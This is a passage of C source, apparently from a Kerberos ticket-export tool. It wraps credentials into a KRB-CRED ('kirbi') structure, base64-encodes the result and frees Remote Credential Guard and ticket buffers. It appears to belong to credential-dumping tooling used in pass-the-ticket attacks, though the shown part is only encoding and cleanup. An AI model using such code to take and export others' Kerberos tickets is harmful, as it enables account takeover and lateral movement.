        //[APP 22] EXPLICIT: wraps the full inner SEQUENCE TLV
        DGB_BUFFER credSeq = {0};
        DgbBufAppendByte(&credSeq, 0x30);
        DgbBufAppendDerLen(&credSeq, credContent.length);
        DgbBufAppend(&credSeq, credContent.data, credContent.length);
        DgbBufFree(&credContent);

        DgbBufAppendByte(&kirbi, 0x76);  //application 22 constructed
        DgbBufAppendDerLen(&kirbi, credSeq.length);
        DgbBufAppend(&kirbi, credSeq.data, credSeq.length);
        DgbBufFree(&credSeq);
    }

    //base64 the kirbi
    uint32_t b64Cap = 2 * ((kirbi.length + 2) / 3) * 4 + 16;
    DgbBufInit(kirbiB64Out, b64Cap);
    kirbiB64Out->length = 0;
    if (kirbiB64Out->data) {
        kirbiB64Out->length = kt_b64_encode(kirbi.data, kirbi.length,
            (char*)kirbiB64Out->data, b64Cap);
    }

    DGB_DBG("[DGB] kerbtgs: kirbi %u bytes der, %u chars base64", kirbi.length, kirbiB64Out->length);

    //cleanup
    kt_free_principal_name(&part.sname);
    DgbBufFree(&encCredInfo);
    DgbBufFree(&kirbi);
    dgb_midl_user_free(ukrbOut);
    kt_free_principal_name(&cname);
    dgb_midl_user_free(caraOut);
    dgb_midl_user_free(ctcOut);
    DgbTsFreeRemoteGuardCreds(rg);
    DgbBufFree(&apReqApp);
    DgbBufFree(&tgsRep);

    return kirbiB64Out->length > 0;
}
